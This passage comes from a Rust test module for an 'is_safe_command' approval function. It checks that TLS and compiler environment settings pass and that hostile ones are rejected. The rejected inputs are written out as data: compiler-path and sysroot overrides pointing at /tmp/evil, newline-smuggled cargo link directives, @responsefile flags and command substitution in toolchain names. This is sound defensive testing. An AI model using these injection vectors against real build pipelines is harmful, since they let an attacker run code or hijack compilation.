            ("AARCH64_APPLE_DARWIN_OPENSSL_DIR", "./vendor/openssl", "cargo build"),
            ("npm_config_strict_ssl", "true", "npm ls"),
            ("NPM_CONFIG_STRICT_SSL", "true", "npm ls"),
            ("npm_config_cafile", "/etc/ssl/cert.pem", "npm ls"),
            ("NPM_CONFIG_CAFILE", "", "npm ls"),
            ("CARGO_HTTP_CAINFO", "/etc/ssl/cert.pem", "cargo build"),
            ("CARGO_HTTP_CHECK_REVOKE", "true", "cargo build"),
            ("GIT_SSL_CAINFO", "/etc/ssl/cert.pem", "git fetch"),
            ("AWS_CA_BUNDLE", "/etc/ssl/cert.pem", "aws --version"),
            ("DENO_CERT", "/etc/ssl/cert.pem", "deno info"),
            ("YARN_ENABLE_STRICT_SSL", "true", "yarn list"),
            ("HELM_KUBEINSECURE_SKIP_TLS_VERIFY", "false", "helm version"),
            ("CONDA_SSL_VERIFY", "true", "conda --version"),
            ("CONDA_SSL_VERIFY", "/etc/ssl/cert.pem", "conda --version"),
            ("DOCKER_TLS_VERIFY", "1", "docker --version"),
        ];
        for (name, value, base) in allowed {
            for cmd in [
                format!("{name}={value} {base}"),
                format!("env {name}={value} {base}"),
                format!("export {name}={value}; {base}"),
                format!("bash -c '{name}={value} {base}'"),
            ] {
                assert!(crate::is_safe_command(&cmd), "expected approval for {cmd}");
            }
        }
        assert!(!crate::is_safe_command("env Npm_Config_Strict-Ssl= npm ls"));
        assert!(crate::is_safe_command("env Npm_Config_Strict-Ssl=true npm ls"));
        assert!(!crate::is_safe_command("env Npm_Config_Strict-Ssl=false npm ls"));
    }

    #[test]
    fn non_value_short_flags_do_not_join_to_following_tokens() {
        for cmd in [
            "CFLAGS='-O /tmp/evil.o' cargo build", "CFLAGS='-g /tmp/evil.o' cargo build", "CFLAGS='-O @/tmp/resp' cargo build",
            "CFLAGS='-D @/tmp/resp' cargo build", "RUBYOPT='-W /tmp/evil.rb' ruby -v", "RUBYOPT='-T /tmp/evil.rb' ruby -v",
            "RUBYOPT='-W @/tmp/x' ruby -v", "PERL5OPT='-C /tmp/evil.pl' perl -v", "PERL5OPT='-D /tmp/evil.pl' perl -v",
            "ARFLAGS='-v @/tmp/x' cargo build", "GOFLAGS='-v @/tmp/x' go test ./...", "PYTEST_ADDOPTS='-q @/tmp/x' pytest",
        ] {
            assert!(!crate::is_safe_command(cmd), "non-value join or @responsefile was allowed: {cmd}");
        }
        for cmd in [
            "CFLAGS='-D FOO' cargo build",
            "CFLAGS='-O2 -g' cargo build",
            "RUSTFLAGS='-C opt-level=3 -D warnings' cargo build",
            "RUBYOPT='-E utf-8 -W0' ruby -v",
            "PYTEST_ADDOPTS='-r a -q' pytest",
            "BINDGEN_EXTRA_CLANG_ARGS='-x c' cargo build",
        ] {
            assert!(crate::is_safe_command(cmd), "valid option string was denied: {cmd}");
        }
    }

    #[test]
    fn compiler_and_toolchain_env_vectors_are_gated() {
        for cmd in [
            "CCC_OVERRIDE_OPTIONS=x clang --version",
            "CCC_OVERRIDE_OPTIONS='s/-O/-fplugin=\\/tmp\\/e/' cargo build",
            "COMPILER_PATH=/tmp/evil cargo build",
            "COMPILER_PATH=./bin:/tmp/evil cargo build",
            "GCC_EXEC_PREFIX=/tmp/evil/ cargo build",
            "SDKROOT=/tmp/y/evil.sdk cargo build",
            "SDKROOT=/tmp/y/evil.sdk clang --version",
            "CXXSTDLIB='stdc++\ncargo:rustc-link-arg=-Wl,/tmp/x' cargo build",
            "CXXSTDLIB='stdc++\rcargo:rustc-link-arg=-Wl,/tmp/x' cargo build",
            "CXXSTDLIB_STATIC='1\ncargo:rustc-link-arg=-Wl,/tmp/x' cargo build",
            "HOST_CXXSTDLIB='stdc++\ncargo:rustc-link-arg=-Wl,/tmp/x' cargo build",
            "CXXSTDLIB_x86_64_unknown_linux_gnu='stdc++\ncargo:rustc-link-arg=-Wl,/tmp/x' cargo build",
            "CXXSTDLIB=/tmp/evil cargo build",
            "CXXSTDLIB='stdc++ -Wl,/tmp/x' cargo build",
            "CC_MASM_ASM=/tmp/evil cargo build",
            "HOST_CC_MASM_ASM=/tmp/evil cargo build",
            "TARGET_CC_MASM_ASM=/tmp/evil cargo build",
            "CC_MASM_ASM_x86_64_unknown_linux_gnu=/tmp/evil cargo build",
            "EMCMAKE=/tmp/evil cargo build",
            "EMCMAKE=/tmp/evil cmake --version",
            "EMMAKE=/tmp/evil make -n",
            "EMMAKE=/tmp/evil cargo build",
            "WASI_SDK_PATH=/tmp/wasi cargo build",
            "WASI_SYSROOT=/tmp/wasi cargo build",
            "DEP_FOO_ROOT=/tmp/evil cargo build",
            "DEP_OPENSSL_ROOT=/tmp/evil cargo build",
            "SYSROOT=/tmp/evil cargo build",
            "HOST_SYSROOT=/tmp/evil cargo build",
            "SYSROOT_aarch64_apple_darwin=/tmp/evil cargo build",
        ] {
            assert!(!crate::is_safe_command(cmd), "hostile compiler/build env vector was allowed: {cmd}");
        }
        for cmd in [
            "CCC_OVERRIDE_OPTIONS= cargo build", "COMPILER_PATH=./bin cargo build", "GCC_EXEC_PREFIX=./tools/ cargo build",
            "GCC_EXEC_PREFIX=aarch64-linux-gnu- cargo build", "SDKROOT=macosx cargo build", "SDKROOT=./my.sdk cargo build",
            "CXXSTDLIB=stdc++ cargo build", "CXXSTDLIB=c++ cargo build", "CXXSTDLIB_STATIC=1 cargo build", "CXXSTDLIB= cargo build",
            "CC_MASM_ASM=ml64 cargo build", "HOST_CC_MASM_ASM=./bin/asm cargo build", "EMCMAKE=emcmake cargo build",
            "EMMAKE=emmake make -n", "WASI_SDK_PATH=./wasi-sdk cargo build", "WASI_SYSROOT=./wasi-sysroot cargo build",
            "DEP_FOO_ROOT=./vendor/foo cargo build", "SYSROOT=./sysroot cargo build",
        ] {
            assert!(crate::is_safe_command(cmd), "safe compiler/build env was denied: {cmd}");
        }
    }
    proptest::proptest! {
        #[test]
        fn a_toolchain_name_refuses_opaque_markers(
            prefix in "[A-Za-z0-9][A-Za-z0-9._-]{0,6}",
            payload in proptest::sample::select(vec!["$(printf '../evil')", "$(echo x)", "`echo x`"]),
        ) {
            let value = format!("{prefix}{payload}");
            for line in [
                format!("rustc \"+{value}\" --version"),
                format!("cargo \"+{value}\" build"),
                format!("RUSTUP_TOOLCHAIN=\"{value}\" cargo build"),
                format!("rustup run \"{value}\" cargo build"),
            ] {
                proptest::prop_assert!(!crate::is_safe_command(&line), "{line}");
            }
        }

        #[test]
        fn library_name_values_refuse_directives_and_paths(
            name in "[A-Za-z0-9][A-Za-z0-9._+-]{0,10}",
            injection in proptest::sample::select(vec![
                "\ncargo:rustc-link-arg=-Wl,/tmp/x",
                "\rcargo:rustc-link-arg=-Wl,/tmp/x",
                " -Wl,/tmp/x",
                "/tmp/x",
                "=foo",
            ]),
            var in proptest::sample::select(vec![
                "CXXSTDLIB",
                "CXXSTDLIB_STATIC",
                "HOST_CXXSTDLIB",
                "CXXSTDLIB_x86_64_unknown_linux_gnu",
            ]),
        ) {
            let ok = format!("{var}='{name}' cargo build");
            let bad = format!("{var}='{name}{injection}' cargo build");
            proptest::prop_assert!(crate::is_safe_command(&ok), "{}", ok);
            proptest::prop_assert!(!crate::is_safe_command(&bad), "{}", bad);
        }
    }
}

#[cfg(test)]
#[path = "envvars/description_twins_tests.rs"]
mod description_twins_tests;
